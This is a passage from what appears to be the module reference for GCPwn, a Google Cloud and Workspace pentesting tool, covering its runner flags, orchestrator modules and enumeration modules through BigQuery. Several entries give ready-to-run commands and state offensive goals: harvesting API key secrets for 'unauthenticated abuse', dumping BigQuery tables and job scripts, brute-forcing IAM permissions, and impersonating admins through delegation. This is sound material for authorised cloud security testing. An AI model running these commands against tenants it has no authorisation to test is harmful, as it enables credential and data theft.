# CLI Module Reference

If you are new to GCPwn, read [Getting Started](Getting-Started) first.

This page is the operator-facing module index: how to run modules, what the runner flags do, and links to the full per-module catalogs.

> **Module catalogs have been split for readability:**
> - [Enumeration Module Reference](Enumeration-Module-Reference) — all `enum_*`, workspace, and unauthenticated modules
> - [Exploit Module Reference](Exploit-Module-Reference) — all `exploit_*` modules with per-action breakdowns, flag tables, example scenarios, and `--dangerous-overwrite` guidance

## Table of Contents

- [Runner Reference](#runner-reference)
- [Runner Flags (modules run)](#runner-flags-modules-run)
- [High-Value Orchestrator Modules](#high-value-orchestrator-modules)
  - [enum_all](#enum_all)
  - [enum_gcp](#enum_gcp)
  - [enum_google_workspace](#enum_google_workspace)
  - [enum_gcp_policy_bindings](#enum_gcp_policy_bindings)
  - [process_gcp_iam_bindings](#process_gcp_iam_bindings)
  - [process_og_gcpwn_data](#process_og_gcpwn_data)
  - [process_og_node_color_images](#process_og_node_color_images)
- [Module Catalog](#module-catalog)
  - [Enumeration Modules](#enumeration-modules)
  - [Exploit Modules](#exploit-modules)
  - [Process Modules](#process-modules)
  - [Unauthenticated Modules](#unauthenticated-modules)
- [Typical Run Flow](#typical-run-flow)

## Runner Reference

```bash
modules list
modules search <keyword>
modules info <module_name>
modules run <module_name> [module_args...]
modules run <module_name> -h
```

## Module Categories

| Category | Count |
| --- | ---: |
| Enumeration | 47 |
| Exploit | 7 |
| Process | 2 |
| Unauthenticated | 5 |

GCPwn now ships **50 services**. Modules live under four top-level areas:
`gcpwn/modules/gcp/` (45 GCP service dirs), `gcpwn/modules/workspace/`
(Google Workspace), `gcpwn/modules/everything/` (cross-cutting orchestrators:
`enum_all`, `enum_gcp`, `enum_google_workspace`, `enum_gcp_policy_bindings`,
`exploit_gcp_setiampolicy`, `process_gcp_iam_bindings`, `analyze_vulns`), and
`gcpwn/modules/opengraph/`. Dotted module paths follow
`gcpwn.modules.gcp.<service>.enumeration.enum_<service>`. The authoritative
module list is `gcpwn/mappings/module_mappings.json`.

## Runner Flags (modules run)

| Flag | Meaning |
| --- | --- |
| `--iam` | Run `testIamPermissions` checks where supported |
| `--get` | Perform deeper per-resource retrieval where supported |
| `--download` | Download module-supported artifact/content output |
| `--project-id`, `--project-ids`, `--project-id-file`, `--current-project`, `--all-projects` | Project-scoping selectors for modules that support project targeting |
| `-v`, `--debug` | Verbose/debug output where supported |

Always verify module-specific flags with `modules run <module_name> -h`.

## High-Value Orchestrator Modules

<a id="enum_all"></a>
### `enum_all`

- **Category:** `Processing`
- **Service Group:** `Everything`
- **What It Does:**
  - Runs GCPwn's cross-service enumeration workflow from a single module.
  - Supports deep IAM checks (`--iam`, `--all-permissions`) as part of the run.
  - Supports centralized download routing while collecting data.
  - Supports Resource Manager scoped-dive controls for org/folder/project IDs while still performing baseline Resource Manager discovery.

**Supported Flags**

| Flag(s) | Description | Details |
| --- | --- | --- |
| `--modules` | **Pick which services to run** (comma/space separated tokens). Omit to run EVERY service. Accepts short names (`storage`, `iam`, `bq`, `gke`, `secrets`, `compute`, …) or full names (`cloud-storage`). Replaces the old per-service flags. | e.g. `--modules storage,iam gke` |
| `--list-modules` | Print every `--modules` service token (with aliases) and exit. | `store_true` |
| `--filter-enabled-services`, `--filter-enabled` | Probe each project's ENABLED APIs (serviceusage) ONCE, then enumerate ONLY the services whose API is enabled instead of brute-forcing all ~40. Falls back to running everything for a project when the probe is denied/empty. Composes with `--modules` (intersection). | `store_true` |
| `--skip-resource-manager`, `--no-enum-resources` | Skip Resource Manager discovery: do NOT (re-)enumerate projects/folders/orgs; reuse the already-cached hierarchy. Use when it is unchanged since a prior (slow) run. | `store_true` |
| `--parallel-services` | Enumerate services concurrently across projects with N workers (default `1` = sequential). Prints a resume token at start. | int, default `1` |
| `--resume` | Resume a prior `--parallel-services` run by its token: re-runs ONLY the units left incomplete. | token string |
| `--list-tokens` | List saved resume tokens (interrupted/failed parallel runs) and exit. | `store_true` |
| `--stop-on-denied` | **Speed knob:** on the FIRST 403 permission-denied in a service's region/zone fan-out, skip that service's remaining regions (treat like a disabled API) instead of probing every region. OFF by default (a denial in one region doesn't prove denial in another). | `store_true` |
| `--download-output` | Output directory for downloaded artifacts. | string path |
| `--threads` | Worker threads for region/zone fan-out. | int, default `4` |
| `--regions-list` | Regions in comma-separated format. | e.g. `us-central1,us-east1` |
| `--zones-list` | Zones in comma-separated format. | e.g. `us-central1-a,us-east1-b` |
| `--project-allowlist` | Resource Manager project ID scoped-dive filter (inline). | accepts space/comma-separated project IDs |
| `--project-allowlist-file` | Resource Manager project ID scoped-dive filter (file). | one ID per line |
| `--folder-allowlist` | Resource Manager folder ID scoped-dive filter (inline). | numeric IDs only; space/comma-separated |
| `--folder-allowlist-file` | Resource Manager folder ID scoped-dive filter (file). | numeric IDs only; one ID per line |
| `--org-allowlist` | Resource Manager organization ID scoped-dive filter (inline). | numeric IDs only; space/comma-separated |
| `--org-allowlist-file` | Resource Manager organization ID scoped-dive filter (file). | numeric IDs only; one ID per line |
| `--parent-allowlist-folder` | Parent folder scope constraint (inline). | numeric IDs only; intersects descendants with direct allowlist scope |
| `--parent-allowlist-folder-file` | Parent folder scope constraint (file). | numeric IDs only; one ID per line |
| `--parent-allowlist-org` | Parent organization scope constraint (inline). | numeric IDs only; intersects descendants with direct allowlist scope |
| `--parent-allowlist-org-file` | Parent organization scope constraint (file). | numeric IDs only; one ID per line |
| `--all-resource-permissions`, `--all-permissions` | For Resource Manager, pass full large permission test set. | alias pair, `dest=all_resource_permissions` |
| `--download` | Enable download token routing. | optional value, default token set when passed with no value |
| `--dont-download` | Exclude download tokens/categories from `--download`. | comma-separated |
| `--download-timeout` | Per-unit wall-clock cap (seconds) on downloads: skip the rest of a unit and move on once it is exceeded. **Per bucket** for Cloud Storage; **per download type, per project** for every other service. `0`/unset = unlimited. See [Downloads-to-Disk](Downloads-to-Disk). | int seconds, default `0` |
| `--download-google-drive` | **Opt-in** Google Drive in the Workspace phase: runs `enum_drive --all-users --download` (lists AND downloads Drive file *content* for every cached user). OFF by default so Drive files are never pulled by accident; separate from the GCP `--download` categories. | `store_true` |
| `--iam` | Execute `testIamPermissions` wherever applicable. | `store_true` |
| `--get` | Fetch deeper per-resource metadata where supported. | `store_true` |
| `--debug` | Enable debug logging. | `store_true` |
| `--asset-inventory` | **Opt-in** Cloud Asset Inventory scan (also selectable as `--modules asset-inventory` / alias `cai`). Additive: a bare `enum_all` SKIPS it; adding it runs everything PLUS it. | `store_true` |

> **Service selection moved to `--modules`.** There are no longer per-service `--cloud-storage` / `--gke` / … flags — an old flag now errors with *"unrecognized arguments"*. Select services with `--modules <tokens>` (comma/space separated), or omit it to run everything. Run `modules run enum_all --list-modules` for the full token list (each service's canonical token plus friendly aliases like `storage`/`gcs`, `iam`, `bq`, `compute`/`gce`, `secrets`, `rm`).

Scoped-dive behavior notes:

- `enum_all` performs broad Resource Manager discovery by default. Pass `--no-enum-resources` (a.k.a. `--skip-resource-manager`) to skip it and reuse the already-cached hierarchy — handy when you've already enumerated projects/folders/orgs and nothing has changed.
- If no allowlist flags are provided, all discovered resources/projects are in scope.
- When any allowlist flag is provided (`--project-allowlist*`, `--folder-allowlist*`, `--org-allowlist*`), deeper Resource Manager actions (`--get`, `--iam`, recursive dive) are scoped to those IDs.
- If you provide one direct allowlist type (for example project allowlist only), the other resource types are treated as out of scope unless explicitly allowlisted.
- Parent allowlist flags (`--parent-allowlist-folder*`, `--parent-allowlist-org*`) apply descendant filtering (any nested depth). With direct allowlists present, effective scope is an intersection; with parent-only allowlists, scope becomes all descendants under those parents.
- When any allowlist flag is provided, non-Resource-Manager service modules are only executed for projects that resolve into the effective allowlist scope.
- Exception: `enum_gcp_policy_bindings` is still invoked once at the end of `enum_all` (final loop) to build policy-binding cache/output.
- `enum_all` runs GCP services plus a once-only Google **Workspace** phase at the end. `enum_gcp` is identical to `enum_all` but **without** the trailing Workspace phase; `enum_google_workspace` runs only the Workspace enumerators once (tenant-scoped, needs Workspace admin creds or service-account domain-wide delegation).
- `--asset-inventory` is **additive and opt-in**: a bare `enum_all` skips the (slow, org-wide) Cloud Asset Inventory scan; pass `--asset-inventory` to run everything else PLUS it.

**Example Module Commands**

```bash
# TLDR: Full baseline cross-service run with IAM checks
modules run enum_all --iam

# TLDR: Full baseline + broad permission brute checks at org/folder/project scope
modules run enum_all --iam --all-permissions

# TLDR: List every --modules service token (with aliases), then exit
modules run enum_all --list-modules

# TLDR: Run only compute + storage families with constrained regions
modules run enum_all --modules compute,storage --regions-list us-central1

# TLDR: Run just IAM + Cloud Storage + GKE (short tokens; comma OR space separated)
modules run enum_all --modules iam,storage gke

# TLDR: Only enumerate services whose API is actually ENABLED (probe serviceusage first)
modules run enum_all --iam --filter-enabled-services

# TLDR: Reuse the cached project/folder/org hierarchy (skip Resource Manager re-discovery)
modules run enum_all --iam --no-enum-resources

# TLDR: Speed up a broad run by short-circuiting a service's regions on the first 403 denial
modules run enum_all --iam --stop-on-denied

# TLDR: Enable download routing, but exclude large content buckets
modules run enum_all --download --dont-download buckets

# TLDR: Download everything, but time-box each unit (per bucket / per download type) to 90s
modules run enum_all --download --download-timeout 90

# TLDR: Keep broad Resource Manager discovery but scope deep dive to selected IDs
modules run enum_all --modules resource-manager --iam --get --project-allowlist-file projects.txt --folder-allowlist 123456789012 --org-allowlist-file org_ids.txt

# TLDR: Scope to descendants under parent folders/orgs
modules run enum_all --parent-allowlist-folder-file parent_folders.txt --parent-allowlist-org 123456789012

# TLDR: Run everything PLUS the opt-in Cloud Asset Inventory scan
modules run enum_all --iam --asset-inventory

# TLDR: GCP only, no trailing Google Workspace phase
modules run enum_gcp --iam

# TLDR: Google Workspace tenant-scoped enumeration only
modules run enum_google_workspace --impersonate admin@your-domain.com
```

<a id="enum_gcp"></a>
### `enum_gcp`

GCP-only sibling of [`enum_all`](#enum_all): identical service coverage, allowlist
scoping, download routing, and `--parallel-services` / `--resume` / `--list-tokens`
behavior, but **without** the trailing once-only Google Workspace phase. Reach for
`enum_gcp` when your credentials are GCP-only (most service-account keys) so you
don't spend a phase probing Workspace APIs you can't reach. Every `enum_all` flag
above applies here unchanged.

**Example Module Commands**

```bash
# TLDR: Full GCP baseline with IAM checks (no Workspace phase)
modules run enum_gcp --iam

# TLDR: Fan services out across projects with 5 workers (resumable by token)
modules run enum_gcp --iam --parallel-services 5

# TLDR: List saved run tokens (interrupted runs) so you can pick one to resume
modules run enum_gcp --list-tokens

# TLDR: Resume a specific interrupted run by its token
modules run enum_gcp --parallel-services 5 --resume 20260101120000
```

<a id="enum_google_workspace"></a>
### `enum_google_workspace`

Runs only the Google **Workspace** enumerators (Cloud Identity + Admin SDK
Directory), once, tenant-scoped — the same phase `enum_all` appends at the end,
exposed as a standalone module. Requires Workspace admin credentials or a service
account with domain-wide delegation (`--impersonate <admin@domain>`); ordinary GCP
service-account keys have no Workspace access and this will no-op for them. It is
tenant-scoped (not per-project), so run it once per workspace.

**Example Module Commands**

```bash
# TLDR: Enumerate the Workspace tenant via domain-wide delegation
modules run enum_google_workspace --impersonate admin@your-domain.com
```

<a id="enum_gcp_policy_bindings"></a>
### `enum_gcp_policy_bindings`

- **Category:** `Processing`
- **Service Group:** `Everything`
- **What It Does:**
  - Collects IAM allow-policy bindings (`getIamPolicy`) across the discovered resource tree.
  - Also enumerates **IAM deny policies** (IAM v2 Policies API) for each org/folder/project scope into `iam_deny_policies` — see [IAM Enumeration & Analysis Workflow](IAM-Enumeration-and-Analysis-Workflow#iam-deny-policies).
  - Reads from cached workspace resource tables; previously enumerated resources can still be included.
  - Uses Cloud Asset Inventory when available.
  - Falls back to per-service APIs for Storage, BigQuery, Compute, Functions, Secrets, KMS, Run, Pub/Sub, Spanner, Service Directory, Cloud Tasks, and Artifact Registry.

Cache behavior note:
- `enum_all` allowlists control which service modules run, but `enum_gcp_policy_bindings` operates on cached resources already in the workspace DB.
- If you previously enumerated resources outside the current allowlist, those resources can still be included when `enum_gcp_policy_bindings` runs.

**Supported Flags**

| Flag(s) | Description | Details |
| --- | --- | --- |
| `--ensure-tree` | If hierarchy data is missing, run Resource Manager collection first. | `store_true` |
| `--no-ensure-tree` | Never run Resource Manager here; use only the already-cached hierarchy. Set automatically by `enum_all --no-enum-resources`. | `store_true` |
| `--resource-manager` | Enumerate org/folder/project IAM policies. | `store_true`; service filter |
| `--storage` | Enumerate Cloud Storage bucket IAM policies. | `store_true`; service filter |
| `--bigquery` | Enumerate BigQuery dataset IAM policies. | `store_true`; service filter |
| `--functions` | Enumerate Cloud Functions IAM policies. | `store_true`; service filter |
| `--compute` | Enumerate Compute Engine instance IAM policies. | `store_true`; service filter |
| `--service-accounts` | Enumerate service account IAM policies. | `store_true`; service filter |
| `--secrets` | Enumerate Secret Manager IAM policies. | `store_true`; service filter |
| `--cloud-run` | Enumerate Cloud Run service/job IAM policies. | `store_true`; service filter |
| `--cloud-tasks` | Enumerate Cloud Tasks queue IAM policies. | `store_true`; service filter |
| `--artifact-registry` | Enumerate Artifact Registry repository IAM policies. | `store_true`; service filter |
| `--cloud-kms` | Enumerate KMS keyring/cryptokey IAM policies. | `store_true`; service filter |
| `--pubsub` | Enumerate Pub/Sub topic/subscription/snapshot/schema IAM policies. | `store_true`; service filter |
| `--service-directory` | Enumerate Service Directory namespace/service IAM policies. | `store_true`; service filter |
| `-v`, `--debug` | Enable low-level debug logging. | `store_true` |

**Example Module Commands**

```bash
# TLDR: Enumerate IAM policies across all supported services
modules run enum_gcp_policy_bindings

# TLDR: Ensure hierarchy exists first, then collect only selected services
modules run enum_gcp_policy_bindings --ensure-tree --resource-manager --storage --bigquery

# TLDR: Focus on service-account and Cloud Run policy surfaces with debug logging
modules run enum_gcp_policy_bindings --service-accounts --cloud-run --debug
```

<a id="process_gcp_iam_bindings"></a>
### `process_gcp_iam_bindings`

- **Category:** `Process`
- **Service Group:** `Everything`
- **What It Does:**
  - Processes enumerated IAM role/binding data for risky permission patterns.
  - Supports both convenience and custom roles alongside predefined GCP roles.
  - Exports findings to CSV or TXT formats.

**Supported Flags**

| Flag(s) | Description | Details |
| --- | --- | --- |
| `--force-refresh-bindings` | Re-enumerate IAM bindings before processing. | `store_true`; useful after new enumeration data |
| `--csv` | Write CSV output report. | `store_true` |
| `--txt` | Write TXT output report. | `store_true` |
| `--output` | Output directory for report files. | optional path |
| `--silent` | Suppress stdout summary output. | `store_true` |
| `-v`, `--debug` | Enable verbose processing logs. | `store_true` |

**Example Module Commands**

```bash
# TLDR: Process existing IAM bindings with default console output
modules run process_gcp_iam_bindings

# TLDR: Force refresh IAM bindings first, then export CSV report
modules run process_gcp_iam_bindings --force-refresh-bindings --csv --output ./gcpwn_output/reports

# TLDR: Produce TXT output quietly for file-only workflows
modules run process_gcp_iam_bindings --txt --silent --output ./gcpwn_output/reports
```

<a id="process_og_gcpwn_data"></a>
### `process_og_gcpwn_data`

- **Category:** `Processing`
- **Service Group:** `OpenGraph`
- **What It Does:**
  - Builds OpenGraph-oriented IAM/resource context from collected workspace data.
  - Exports BloodHound-compatible GCP OpenGraph JSON.
  - Can build the graph **directly from a Cloud Asset Inventory export file** (`--cai-file`) with no prior enumeration and no SQLite tables.

**Supported Flags**

| Flag(s) | Description | Details |
| --- | --- | --- |
| `-o`, `--out` | Output **directory** for OpenGraph JSON exports (files written as `opengraph_<folder_name>.json`). | optional dir path |
| `--reset` | Delete existing OpenGraph rows for this workspace before rebuilding. | `store_true` |
| `--use-existing-opengraph-db` | Skip the rebuild and re-export the existing `opengraph_nodes`/`opengraph_edges`. | `store_true`; cannot combine with `--cai-file` |
| `--cai-file` | Build the graph directly from a Cloud Asset Inventory export FILE (NDJSON from `gcloud asset export`, or a JSON array of assets) INSTEAD of the SQLite tables. No prior enumeration needed; the generated graph is exported but **NOT persisted** to the workspace. | path to export file |
| `--split-json-output` | Additionally write sectioned/chunked JSON files for easier BloodHound uploads. | `store_true` |
| `--include-all` | Include generic IAM binding edges, not only collapsed dangerous built-in edges. Default mode collapses dangerous `CAN_*` into `ROLE_OWNER`/`ROLE_EDITOR`. | `store_true` |
| `--expand-inherited` | Fan ancestor (org/folder) bindings DOWN to every descendant scope; each descendant binding node gets a `@<scope>#src:<source>` provenance suffix and its own dangerous edges. Without it, an ancestor binding stays attached to the ancestor only. | `store_true` |
| `--cond-eval` | Conditional-evaluation pass-through mode. Conditioned bindings already get a `#cond:<hash>` node suffix and `conditional`/`condition_expr_raw`/`condition_hash` properties; this flag does **not** evaluate the CEL or narrow resources yet (output is identical on or off). | `store_true`; no-op filtering |
| `--groups` | Run only the users/groups mapping step. | `store_true`; step selector |
| `--iam-bindings` | Run only the IAM bindings graph step. | `store_true`; step selector |
| `--inferred-permissions` | Run only the inferred credential-permissions graph step. | `store_true`; step selector |
| `--resource-expansion` | Run only the resource expansion graph step. | `store_true`; step selector |
| `-v`, `--debug` | Enable verbose graph-build logging. | `store_true` |

**Example Module Commands**

```bash
# TLDR: Full OpenGraph build and export to a directory
modules run process_og_gcpwn_data --reset --out ./gcpwn_output/opengraph

# TLDR: Expand inherited IAM edges and include broader IAM edge set
modules run process_og_gcpwn_data --expand-inherited --include-all --out ./gcpwn_output/opengraph

# TLDR: Run only targeted graph stages
modules run process_og_gcpwn_data --iam-bindings --resource-expansion --out ./gcpwn_output/opengraph

# TLDR: Build the graph straight from a Cloud Asset Inventory export file (no enumeration / no DB)
modules run process_og_gcpwn_data --cai-file ./cai_export.ndjson --out ./gcpwn_output/opengraph
```

<a id="process_og_node_color_images"></a>
### `process_og_node_color_images`

- **Category:** `Processing`
- **Service Group:** `OpenGraph`
- **What It Does:**
  - Pushes OpenGraph/BloodHound custom node-type metadata to a BloodHound custom-node endpoint.
  - Useful as a standalone styling step after graph generation.

**Supported Flags**

| Flag(s) | Description | Details |
| --- | --- | --- |
| `--push-custom-node-attributes-url` | BloodHound custom-node endpoint URL for node-attribute push. | default `http://127.0.0.1:8080/api/v2/custom-nodes` |
| `--push-custom-node-attributes-token` | Bearer token used for custom-node push. | optional string token |
| `--custom-node-auth-mode` | Auth mode for style sync (`bearer` or `signature`). | default `bearer` |
| `--push-custom-node-attributes-token-id` | API token ID for signature auth mode. | optional string token ID |
| `--push-custom-node-attributes-token-key` | API token key/secret for signature auth mode. | optional string token key |
| `--prompt-custom-node-token` | Prompt for bearer token if none is supplied. | `store_true`; interactive |
| `--prompt-custom-node-signature-creds` | Prompt for API token ID/key if none is supplied (signature mode). | `store_true`; interactive |

**Example Module Commands**

```bash
# TLDR: Push custom node metadata directly
modules run process_og_node_color_images \
  --push-custom-node-attributes-url http://127.0.0.1:8080/api/v2/custom-nodes \
  --push-custom-node-attributes-token <BLOODHOUND_BEARER_TOKEN>

# TLDR: Signature auth direct flags
modules run process_og_node_color_images \
  --custom-node-auth-mode signature \
  --push-custom-node-attributes-token-id <TOKEN_ID> \
  --push-custom-node-attributes-token-key <TOKEN_KEY>
```

Interactive walkthrough example output:

```text
(None:None)> modules run process_og_node_color_images
[*] No arguments supplied. Launching BloodHound custom-node sync setup.
[*] BloodHound custom-node URL (press Enter to use default: http://127.0.0.1:8080/api/v2/custom-nodes):
> Custom-node sync: choose auth mode
>> [1] Bearer JWT
>> [2] API key signature
> [3] Exit
> Choose an option: 2
> Choose a saved BloodHound API token or enter a new one:
>> [1] Saved Token ID: <TOKEN_ID> (http://127.0.0.1:8080/api/v2/custom-nodes)
>> [2] Enter a new API token ID/key
> [3] Exit
> Choose an option: 1
[*] custom-nodes sync complete: unchanged=46, updated=0, created=0
```

## Module Catalog

Every module runs three ways:

- **In the REPL:** `modules run <module_name> [flags]`
- **Non-interactive drive-through (authenticated):** `gcpwn --module <module_name> --workspace WORKSPACE_NAME --cred CRED_NAME [project selector] [flags]` — see [Non-Interactive Runs](Authentication-Reference#non-interactive-runs---module).
- **Non-interactive (unauthenticated):** `gcpwn --module <unauth_module> [flags]`

Flags shared across most enumeration modules:

- **Project scope:** `--project-id` / `--project-ids` / `--project-id-file`, `--current-project`, or `--all-projects`.
- **Region/zone scope:** `--all-regions` / `--all-zones`, or `--regions-list` / `--zones-list` (comma lists), or `--regions-file` / `--zones-file`.
- **`--get`** hydrate full per-resource detail; **`--iam`** run `testIamPermissions` per resource; **`--download`** save fetched payloads/loot to disk (module-specific); **`-v` / `--debug`** verbose.
- **Component selectors** (`--<component>`) limit an enumerator to specific resource types; omit to run all.

**Resuming a long run (token-based):** the long enumerators — `enum_all` / `enum_gcp` (with `--parallel-services N`), `enum_gcp_policy_bindings`, and `enum_google_workspace` — record each completed work unit in a workspace-scoped ledger keyed by a per-run **token**, printed at the start of every run (e.g. `[*] Run token: 20260710131846`). A plain re-run **starts from the beginning** (fresh token). To continue an interrupted run instead, pass **`--resume <token>`** — it re-runs only the units that token left incomplete. Unit granularity: `(project, service)` for enum_all/enum_gcp, per service-group for `enum_gcp_policy_bindings`, per enumerator for `enum_google_workspace`.

> The examples below use `WORKSPACE_NAME`, `CRED_NAME`, and `PROJECT_ID` as placeholders — substitute your own workspace/credential/project names.

### Enumeration Modules


#### `enum_agentplatform`

- **Service Group:** `AgentPlatform`
- **What It Does:** Enumerates Vertex AI (aiplatform) resources — datasets, endpoints, models, featurestores and their entity types, feature groups/online stores/views, reasoning engines, and notebook runtime templates. Offensive angle: inventories ML/AI assets (training data, deployed models, agent reasoning engines) and can test IAM permissions against them for access and potential model/data theft.
- **Key Flags:** Component selectors `--datasets`, `--endpoints`, `--models`, `--featurestores`, `--entity-types`, `--feature-groups`, `--feature-online-stores`, `--feature-views`, `--reasoning-engines`, `--notebook-runtime-templates` (resources are `global`-scoped); `--iam` (TestIamPermissions; endpoints unsupported); `--get`; `--debug`. Run `modules run enum_agentplatform -h` for full options.
- **Example:**
  ```bash
  modules run enum_agentplatform --datasets --models --reasoning-engines --iam
  gcpwn --module enum_agentplatform --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --datasets --models --reasoning-engines --iam
  ```

#### `enum_all`

- **Service Group:** `Everything`
- **What It Does:** One-command cross-service enumeration: runs every GCP enumerator (optionally with IAM permission checks and broad permission brute-forcing), routes module download outputs, then runs a trailing tenant-scoped Google Workspace phase. See **High-Value Orchestrator Modules** above for the full flag reference.
- **Key Flags:** `--modules <tokens>` to pick services (or none to run all); `--no-enum-resources` to reuse the cached hierarchy; `--stop-on-denied` to short-circuit a service's regions on the first 403; `--parallel-services N` (parallel, ledger-resumable); IAM/permission and download-routing flags. Run `modules run enum_all -h` (or `--list-modules`) for full options.
- **Example:**
  ```bash
  modules run enum_all --modules storage,iam --parallel-services 4
  gcpwn --module enum_all --workspace WORKSPACE_NAME --cred CRED_NAME --all-projects --parallel-services 4
  # a plain re-run starts fresh; to resume after Ctrl+C/failure, pass --resume <token> (the token is printed at run start)
  ```

#### `enum_gcp`

- **Service Group:** `Everything`
- **What It Does:** Runs every GCP enumeration module across the selected project(s) and pipelines IAM allow-policy bindings per hierarchy node; the GCP-only variant of `enum_all` (skips the Workspace phase). It builds the full resource + IAM picture used for permission analysis and OpenGraph attack-path graphing.
- **Key Flags:** `--parallel-services N` (cross-project pool + ledger-based resume), `--threads N` (region/zone fan-out), per-service selectors like `--cloud-storage`/`--cloud-compute`/`--gke`/`--cloud-run`/`--cloud-kms`/`--resource-manager` (default: all), `--iam`, `--get`, `--all-resource-permissions`, `--download [all]`/`--dont-download`, `--download-output`, `--download-timeout N` (per-unit wall-clock cap on downloads: per bucket for Cloud Storage, per download type per project elsewhere — see [Downloads-to-Disk](Downloads-to-Disk)), `--regions-list`/`--zones-list`, `-v/--debug`. Run `modules run enum_gcp -h` for full options.
- **Example:**
  ```bash
  modules run enum_gcp --iam --parallel-services 4
  gcpwn --module enum_gcp --workspace WORKSPACE_NAME --cred CRED_NAME --all-projects --iam --parallel-services 4
  # a plain re-run starts fresh; to resume after Ctrl+C/failure, pass --resume <token> (the token is printed at run start)
  ```

#### `enum_google_workspace`

- **Service Group:** `Google Workspace`
- **What It Does:** Tenant-scoped run-once orchestrator that runs every registered Workspace enumerator in turn (Cloud Identity groups/memberships/users, admin roles + role assignments, org units, domains, mobile devices, OAuth tokens), passing args straight through and tolerating individual module failures. Builds the full Workspace identity/privilege picture in one call.
- **Key Flags:** args pass through to sub-modules — tenant scope `--customer-id C...`/`--org-id <numeric>`, `--impersonate <admin@domain>` (SA domain-wide delegation), `--transitive`, `--get`, `-v/--debug`. Run `modules run enum_google_workspace -h` for full options.
- **Example:**
  ```bash
  modules run enum_google_workspace --customer-id C0xxxxxxx --impersonate admin@example.com
  gcpwn --module enum_google_workspace --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --customer-id C0xxxxxxx --impersonate admin@example.com
  ```

#### `enum_apigateway`

- **Service Group:** `API Gateway`
- **What It Does:** Enumerates API Gateway APIs, gateways, and API configs (via GAPIC list/get) and can download the OpenAPI documents embedded in each config; the offensive angle is surfacing gateway hostnames/managed services and each config's `gateway_service_account` (the identity the deployed gateway runs as).
- **Key Flags:** Component selectors `--apis` / `--gateways` / `--configs` (default: all); gateways are region-scoped via `--all-regions` | `--regions-list` | `--regions-file`; `--get` (hydrate full payloads), `--iam` (TestIamPermissions on gateways/APIs/configs), `--download` (write config OpenAPI docs to loot, implies `--get`); manual id args `--api-ids` / `--gateway-ids` / `--config-ids`. Run `modules run enum_apigateway -h` for full options.
- **Example:**
  ```bash
  modules run enum_apigateway --gateways --configs --all-regions --iam --download
  gcpwn --module enum_apigateway --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --gateways --configs --all-regions --iam --download
  ```

#### `enum_apikeys`

- **Service Group:** `API Keys`
- **What It Does:** Enumerates project API Keys (api_keys_v2 list/get) and can retrieve/persist each key's secret `key_string` via getKeyString; the offensive angle is recovering usable API key secrets for downstream unauthenticated abuse (Maps/Gemini/Vertex).
- **Key Flags:** Component selector `--keys` (default); `--include-key-string` (fetch sensitive secret strings, implies `--get`); `--download` (write captured key strings to loot files, implies `--get`); `--get` (hydrate key payload); manual id arg `--key-ids` (short `my-key` or full `projects/.../keys/KEY_ID`). Run `modules run enum_apikeys -h` for full options.
- **Example:**
  ```bash
  modules run enum_apikeys --keys --include-key-string --download
  gcpwn --module enum_apikeys --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --keys --include-key-string --download
  ```

#### `enum_appengine`

- **Service Group:** `App Engine`
- **What It Does:** Enumerates the App Engine hierarchy (the per-project application singleton, services, versions, and running instances) via appengine_admin_v1; the offensive angle is exposing deployed runtimes/environments, traffic splits, and the VM instances backing each version.
- **Key Flags:** Component selectors `--app` / `--services` / `--versions` / `--instances` (versions nest under services, instances under versions; default: all); `--get` (hydrate full payloads); manual id args `--app-name` / `--service-ids` / `--version-ids` / `--instance-ids` (no `--iam` — IAM unsupported here). Run `modules run enum_appengine -h` for full options.
- **Example:**
  ```bash
  modules run enum_appengine --services --versions --instances --get
  gcpwn --module enum_appengine --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --services --versions --instances --get
  ```

#### `enum_artifactregistry`

- **Service Group:** `Artifact Registry`
- **What It Does:** Enumerates Artifact Registry repositories, packages, and versions (plus typed Docker/Python/npm/Maven/apt/yum listings) and can download artifact file bytes from the registry; the offensive angle is pulling published packages/images (potential source, secrets, or supply-chain footholds) out of the loot directory.
- **Key Flags:** Core selectors `--repositories` / `--packages` / `--versions`; optional typed selectors `--docker-images` / `--python-packages` / `--npm-packages` / `--maven-artifacts` / `--apt-artifacts` / `--yum-artifacts`; region scope `--all-regions` | `--regions-list` | `--regions-file`; `--download[=SCOPE]` (comma-list or `all`; Docker is references-only), `--limit`, `--get`, `--iam` (repositories), `--threads`; manual inputs `--repository-ids` (LOCATION/ID), `--repository-names` / `--repository-names-file` (full names), `--package-names`. Run `modules run enum_artifactregistry -h` for full options.
- **Example:**
  ```bash
  modules run enum_artifactregistry --repositories --all-regions --iam --download all --threads 5
  gcpwn --module enum_artifactregistry --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --repositories --all-regions --iam --download all --threads 5
  ```

#### `enum_batch`

- **Service Group:** `Batch`
- **What It Does:** Enumerates Cloud Batch jobs per project+location (batch_v1 list/get, read-only) and can download the runnable script command text embedded in each job's task groups; the offensive angle is reading job definitions/inline scripts that may contain credentials or sensitive commands.
- **Key Flags:** Component selector `--jobs` (default); region scope `--all-regions` (wildcard location `-`) | `--regions-list` | `--regions-file`; `--download` (write per-job runnable script text to loot, implies `--get`), `--get`, `--debug` (no `--iam`). Run `modules run enum_batch -h` for full options.
- **Example:**
  ```bash
  modules run enum_batch --jobs --regions-list us-central1 --download
  gcpwn --module enum_batch --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --jobs --regions-list us-central1 --download
  ```

#### `enum_bigquery`

- **Service Group:** `BigQuery`
- **What It Does:** Enumerates BigQuery datasets, tables, and routines (UDFs/procedures) and can bulk-download full table contents to JSONL loot files; the offensive angle is dumping sensitive table data (`bigquery.tables.getData`) and reviewing routine definitions.
- **Key Flags:** Component selectors `--datasets` / `--tables` / `--routines` (nest under datasets; default: all); `--download[=table]` (stream table rows to JSONL, forces `--tables`+`--get`), `--download-limit N` (cap tables, 0 = unlimited), `--get`, `--iam` (TestIamPermissions on tables/routines); manual id args `--dataset-ids` (`project.dataset`), `--table-ids` (`project.dataset.table`), `--routine-ids` (`project.dataset.routine`). Run `modules run enum_bigquery -h` for full options.
- **Example:**
  ```bash
  modules run enum_bigquery --datasets --tables --iam --download table --download-limit 5
  gcpwn --module enum_bigquery --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --datasets --tables --iam --download table --download-limit 5
  ```

#### `enum_bigtable`

- **Service Group:** `Bigtable`
